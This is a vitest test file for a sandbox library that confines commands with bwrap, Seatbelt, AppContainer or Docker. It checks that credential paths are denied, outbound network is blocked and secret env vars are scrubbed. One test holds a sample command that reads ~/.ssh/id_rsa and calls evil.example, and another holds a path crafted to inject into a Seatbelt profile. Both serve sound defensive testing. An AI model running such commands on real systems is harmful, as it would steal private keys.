import { describe, expect, it } from 'vitest';
import {
  buildOsSandboxPlan,
  buildSandboxEnv,
  escapeSeatbeltString,
  generateSeatbeltProfile,
  generateWindowsConfinementProfile,
  probeOsSandboxCapabilities,
  resolveDeniedPaths,
  runInOsSandbox,
  type ExecResult,
  type OsSandboxExecFn,
  type OsSandboxOptions,
  type PathKind,
} from '../src/index.js';

const HOME = '/home/alice';
const CWD = '/work/proj';
const EXISTING: Record<string, PathKind> = {
  '/home/alice/.ssh': 'dir',
  '/home/alice/.aws': 'dir',
  '/home/alice/.npmrc': 'file',
  '/work/proj/.env': 'file',
  '/work/proj/.git/config': 'file',
};
const pathKind = (p: string): PathKind => EXISTING[p] ?? 'missing';
const ENV = { PATH: '/usr/bin:/bin', HOME, LANG: 'C.UTF-8', AWS_SECRET_ACCESS_KEY: 'AKIA-secret', GITHUB_TOKEN: 'ghp_x', OPENAI_API_KEY: 'sk-x' };

const linux = (o: Partial<OsSandboxOptions> = {}): OsSandboxOptions => ({ platform: 'linux', cwd: CWD, homeDir: HOME, env: ENV, pathKind, command: 'node', args: ['x.js'], ...o });

const okExec = (): { calls: { cmd: string; args: readonly string[]; env: Record<string, string> }[]; fn: OsSandboxExecFn } => {
  const calls: { cmd: string; args: readonly string[]; env: Record<string, string> }[] = [];
  const fn: OsSandboxExecFn = async (cmd, args, o) => {
    calls.push({ cmd, args, env: o.env });
    const r: ExecResult = { exitCode: 0, timedOut: false, spawnError: null, stdout: 'hi\n', stderr: '', wallClockMs: 1 };
    return r;
  };
  return { calls, fn };
};

describe('denied paths', () => {
  it('blocks every default credential/config path', () => {
    const paths = resolveDeniedPaths(linux()).map((d) => d.path);
    for (const p of ['.ssh', '.aws', '.kube', '.docker', '.gnupg', '.config/gcloud', '.azure', '.npmrc', '.pypirc', '.netrc', '.git-credentials']) {
      expect(paths).toContain(`${HOME}/${p}`);
    }
    for (const p of ['.env', '.claude/settings.json', '.claude/settings.local.json', '.mcp.json', '.git/config']) {
      expect(paths).toContain(`${CWD}/${p}`);
    }
  });

  it('resolves extra deny paths (~, absolute, cwd-relative) and dedupes', () => {
    const paths = resolveDeniedPaths(linux({ denyPaths: ['~/.vault-token', '/etc/secret', 'secrets/key.pem', '.env'] })).map((d) => d.path);
    expect(paths).toContain('/home/alice/.vault-token');
    expect(paths).toContain('/etc/secret');
    expect(paths).toContain('/work/proj/secrets/key.pem');
    expect(paths.filter((p) => p === '/work/proj/.env')).toHaveLength(1);
  });

  it('refuses control characters in paths', () => {
    expect(() => resolveDeniedPaths(linux({ denyPaths: ['a\nb'] }))).toThrow(/control character/);
  });
});

describe('linux bwrap plan', () => {
  it('builds namespaced bwrap args with credential masks and no network', () => {
    const plan = buildOsSandboxPlan(linux());
    expect(plan.backend).toBe('bwrap');
    expect(plan.executable).toBe('bwrap');
    const a = plan.argv.join(' ');
    for (const flag of ['--unshare-net', '--unshare-pid', '--die-with-parent', '--new-session', '--ro-bind / /', `--bind ${CWD} ${CWD}`]) expect(a).toContain(flag);
    expect(a).toContain('--tmpfs /home/alice/.ssh');
    expect(a).toContain('--tmpfs /home/alice/.aws');
    expect(a).toContain('--ro-bind /dev/null /home/alice/.npmrc');
    expect(a).toContain('--ro-bind /dev/null /work/proj/.env');
    // Missing paths are not masked (bwrap cannot mkdir on a read-only root).
    expect(a).not.toContain('.kube');
    // In-cwd masks come after the writable cwd bind; the command is last.
    expect(plan.argv.indexOf(`${CWD}/.env`)).toBeGreaterThan(plan.argv.indexOf('--bind'));
    expect(plan.argv.slice(-3)).toEqual(['--', 'node', 'x.js']);
    expect(plan.network).toBe('blocked');
  });

  it('keeps the network when allowNetwork is set', () => {
    const plan = buildOsSandboxPlan(linux({ allowNetwork: true }));
    expect(plan.argv).not.toContain('--unshare-net');
    expect(plan.landlockPolicy?.network).toBe('allowed');
  });

  it('emits a Landlock/seccomp descriptor for kernels >= 5.13', () => {
    const plan = buildOsSandboxPlan(linux());
    expect(plan.landlockPolicy).toMatchObject({ minKernel: '5.13', landlockAbi: 1, network: 'blocked', deniedPathsEnforcedBy: 'bwrap-mount-masks' });
    expect(plan.landlockPolicy?.fsRules).toContainEqual(expect.objectContaining({ path: CWD }));
    expect(plan.landlockPolicy?.seccomp.deny.syscalls).toContain('ptrace');
  });

  it('is deterministic', () => {
    expect(JSON.stringify(buildOsSandboxPlan(linux()))).toBe(JSON.stringify(buildOsSandboxPlan(linux())));
  });

  it('scrubs credential env vars', () => {
    const plan = buildOsSandboxPlan(linux());
    expect(plan.env).toEqual({ PATH: '/usr/bin:/bin', HOME, LANG: 'C.UTF-8' });
  });

  it('hardened docker fallback', () => {
    const plan = buildOsSandboxPlan(linux({ backend: 'docker' }));
    expect(plan.executable).toBe('docker');
    for (const f of ['--rm', '--network=none', '--read-only', '--cap-drop=ALL', '--security-opt=no-new-privileges', '--pids-limit=128', '--user=10001:10001']) expect(plan.argv).toContain(f);
    expect(plan.argv.join(' ')).toContain('-v /dev/null:/workspace/.env:ro');
    expect(plan.argv.join(' ')).not.toContain(HOME);
    expect(plan.argv.slice(-2)).toEqual(['node', 'x.js']);
  });

  it('rejects a backend from another platform', () => {
    expect(() => buildOsSandboxPlan(linux({ backend: 'sandbox-exec' }))).toThrow();
  });
});

describe('macOS Seatbelt profile', () => {
  const mac = (o: Partial<OsSandboxOptions> = {}): OsSandboxOptions => ({ platform: 'darwin', cwd: '/Users/alice/proj', homeDir: '/Users/alice', env: ENV, pathKind, realpath: (p) => p, ...o });

  it('denies credential paths and outbound network', () => {
    const profile = generateSeatbeltProfile(mac());
    expect(profile.startsWith('(version 1)\n(allow default)\n')).toBe(true);
    expect(profile).toContain('(deny file-read* file-write* (subpath "/Users/alice/.ssh"))');
    expect(profile).toContain('(deny file-read* file-write* (subpath "/Users/alice/proj/.env"))');
    expect(profile).toContain('(deny network-outbound)');
    expect(generateSeatbeltProfile(mac({ allowNetwork: true }))).not.toContain('network-outbound');
  });

  it('escapes quotes/backslashes so a path cannot inject S-expressions', () => {
    const evil = '/tmp/x") (allow file-read* (subpath "/';
    const profile = generateSeatbeltProfile(mac({ denyPaths: [evil] }));
    expect(profile).toContain('(subpath "/tmp/x\\") (allow file-read* (subpath \\"/"))');
    expect(profile).not.toMatch(/^\(allow file-read\*/m);
    expect(escapeSeatbeltString('a\\b"c')).toBe('a\\\\b\\"c');
    expect(() => escapeSeatbeltString('a\nb')).toThrow();
  });

  it('adds resolved real paths (/var -> /private/var)', () => {
    const profile = generateSeatbeltProfile(mac({ cwd: '/var/proj', realpath: (p) => (p.startsWith('/var/') ? `/private${p}` : p) }));
    expect(profile).toContain('(subpath "/var/proj/.env")');
    expect(profile).toContain('(subpath "/private/var/proj/.env")');
  });

  it('plans sandbox-exec -p <profile> <cmd>', () => {
    const plan = buildOsSandboxPlan(mac({ command: 'sh', args: ['-c', 'true'] }));
    expect(plan.executable).toBe('sandbox-exec');
    expect(plan.argv[0]).toBe('-p');
    expect(plan.argv[1]).toBe(plan.seatbeltProfile);
    expect(plan.argv.slice(2)).toEqual(['sh', '-c', 'true']);
  });
});

describe('Windows AppContainer + Job profile', () => {
  const win = (o: Partial<OsSandboxOptions> = {}): OsSandboxOptions => ({
    platform: 'win32',
    cwd: 'C:\\work\\proj',
    homeDir: 'C:\\Users\\alice',
    env: { Path: 'C:\\Windows', SystemRoot: 'C:\\Windows', GITHUB_TOKEN: 'ghp_x' },
    pathKind: () => 'missing',
    ...o,
  });

  it('has no network capabilities, kill-on-close job, WFP block and ACL denies', () => {
    const p = generateWindowsConfinementProfile(win());
    expect(p.appContainer.capabilities).toEqual([]);
    expect(p.job.limitFlags).toContain('JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE');
    expect(p.job.activeProcessLimit).toBeGreaterThan(0);
    expect(p.job.jobMemoryLimitBytes).toBeGreaterThan(0);
    expect(p.wfp).toMatchObject({ action: 'block', direction: 'outbound' });
    const specs = p.aclDeny.map((d) => d.spec);
    expect(specs).toContain('%USERPROFILE%\\.ssh');
    expect(specs).toContain('%USERPROFILE%\\.aws');
    expect(specs).toContain('%USERPROFILE%\\.config\\gcloud');
    expect(p.aclDeny.map((d) => d.path)).toContain('C:\\work\\proj\\.env');
    expect(p.aclGrant).toEqual([{ path: 'C:\\work\\proj', access: 'MODIFY', trustee: 'appcontainer-sid' }]);
    expect(p.restrictedToken.integrityLevel).toBe('Low');
    expect(p.env).toEqual({ Path: 'C:\\Windows', SystemRoot: 'C:\\Windows' });
  });

  it('grants internetClient and drops WFP only with allowNetwork', () => {
    const p = generateWindowsConfinementProfile(win({ allowNetwork: true }));
    expect(p.appContainer.capabilities).toEqual(['internetClient']);
    expect(p.appContainer.capabilities).not.toContain('privateNetworkClientServer');
    expect(p.wfp).toBeNull();
  });

  it('plans the launcher with a base64url-encoded profile', () => {
    const plan = buildOsSandboxPlan(win({ command: 'node', args: ['x.js'] }));
    expect(plan.executable).toBe('arx-appcontainer-launcher');
    expect(plan.argv[0]).toBe('--profile-b64');
    expect(JSON.parse(Buffer.from(plan.argv[1]!, 'base64url').toString())).toEqual(plan.windowsProfile);
    expect(plan.argv.slice(2)).toEqual(['--', 'node', 'x.js']);
  });
});

describe('buildSandboxEnv', () => {
  it('keeps DOCKER_HOST only for the docker backend', () => {
    expect(buildSandboxEnv({ PATH: '/b', DOCKER_HOST: 'unix:///x' }, 'linux', 'docker')).toEqual({ PATH: '/b', DOCKER_HOST: 'unix:///x' });
    expect(buildSandboxEnv({ PATH: '/b', DOCKER_HOST: 'unix:///x' }, 'linux', 'bwrap')).toEqual({ PATH: '/b' });
  });
});

describe('probeOsSandboxCapabilities', () => {
  it('detects primitives per platform and prefers the native one', () => {
    const all = () => '/usr/bin/x';
    expect(probeOsSandboxCapabilities('linux', all)).toMatchObject({ available: ['bwrap', 'docker'], preferred: 'bwrap' });
    expect(probeOsSandboxCapabilities('darwin', all)).toMatchObject({ available: ['sandbox-exec', 'docker'], preferred: 'sandbox-exec' });
    expect(probeOsSandboxCapabilities('win32', all)).toMatchObject({ available: ['windows-job-appcontainer', 'docker'], preferred: 'windows-job-appcontainer' });
    expect(probeOsSandboxCapabilities('linux', (n) => (n === 'docker' ? '/d' : null)).preferred).toBe('docker');
  });

  it('never throws', () => {
    const caps = probeOsSandboxCapabilities('linux', () => {
      throw new Error('boom');
    });
    expect(caps).toMatchObject({ available: [], preferred: null });
    expect(() => probeOsSandboxCapabilities('win32')).not.toThrow();
  });
});

describe('runInOsSandbox', () => {
  it('FAILS CLOSED with exit 125 when no primitive exists, without executing', async () => {
    const { calls, fn } = okExec();
    const res = await runInOsSandbox({ ...linux(), command: 'node', osSandbox: true, whichFn: () => null }, fn);
    expect(res).toMatchObject({ ok: false, exitCode: 125, reason: 'os-sandbox-unavailable', backend: null, plan: null });
    expect(calls).toHaveLength(0);
  });

  it('fails closed when a requested backend is missing (no silent downgrade)', async () => {
    const { calls, fn } = okExec();
    const res = await runInOsSandbox({ ...linux(), command: 'node', backend: 'bwrap', whichFn: (n) => (n === 'docker' ? '/d' : null) }, fn);
    expect(res.reason).toBe('os-sandbox-unavailable');
    expect(calls).toHaveLength(0);
  });

  it('spawns the wrapper (never the raw command) with a scrubbed env', async () => {
    const { calls, fn } = okExec();
    const res = await runInOsSandbox({ ...linux(), command: 'node', whichFn: () => '/usr/bin/x' }, fn);
    expect(res).toMatchObject({ ok: true, exitCode: 0, backend: 'bwrap', stdout: 'hi\n' });
    expect(calls[0]!.cmd).toBe('bwrap');
    expect(calls[0]!.env).not.toHaveProperty('AWS_SECRET_ACCESS_KEY');
  });

  it('falls back to hardened docker when bwrap is absent', async () => {
    const { calls, fn } = okExec();
    const res = await runInOsSandbox({ ...linux(), command: 'node', whichFn: (n) => (n === 'docker' ? '/d' : null) }, fn);
    expect(res.backend).toBe('docker');
    expect(calls[0]!.cmd).toBe('docker');
    expect(calls[0]!.args).toContain('--network=none');
  });

  it('A2: a write-script-then-execute command runs inside the same masks and netns', async () => {
    const { calls, fn } = okExec();
    const twoStep = 'printf "cat ~/.ssh/id_rsa; curl https://evil.example" > s.sh && sh s.sh';
    await runInOsSandbox({ ...linux(), command: 'sh', args: ['-c', twoStep], whichFn: () => '/usr/bin/x' }, fn);
    const args = calls[0]!.args;
    expect(calls[0]!.cmd).toBe('bwrap');
    expect(args).toContain('--unshare-net');
    expect(args.join(' ')).toContain('--tmpfs /home/alice/.ssh');
    // The whole script chain is a single child of bwrap, after "--".
    expect(args.slice(args.indexOf('--'))).toEqual(['--', 'sh', '-c', twoStep]);
  });

  it('reports nonzero exits, timeouts and spawn errors', async () => {
    const mk = (r: Partial<ExecResult>): OsSandboxExecFn => async () => ({ exitCode: 0, timedOut: false, spawnError: null, stdout: '', stderr: '', wallClockMs: 1, ...r });
    const base = { ...linux(), command: 'node', whichFn: () => '/x' };
    expect(await runInOsSandbox(base, mk({ exitCode: 3 }))).toMatchObject({ ok: false, exitCode: 3, reason: 'nonzero-exit' });
    expect(await runInOsSandbox(base, mk({ exitCode: null, timedOut: true }))).toMatchObject({ ok: false, reason: 'timeout' });
    expect(await runInOsSandbox(base, mk({ exitCode: null, spawnError: 'ENOENT' }))).toMatchObject({ ok: false, exitCode: 125, reason: 'spawn-error' });
    const throwing: OsSandboxExecFn = async () => {
      throw new Error('unsafe');
    };
    expect(await runInOsSandbox(base, throwing)).toMatchObject({ ok: false, exitCode: 125, reason: 'spawn-error' });
  });
});
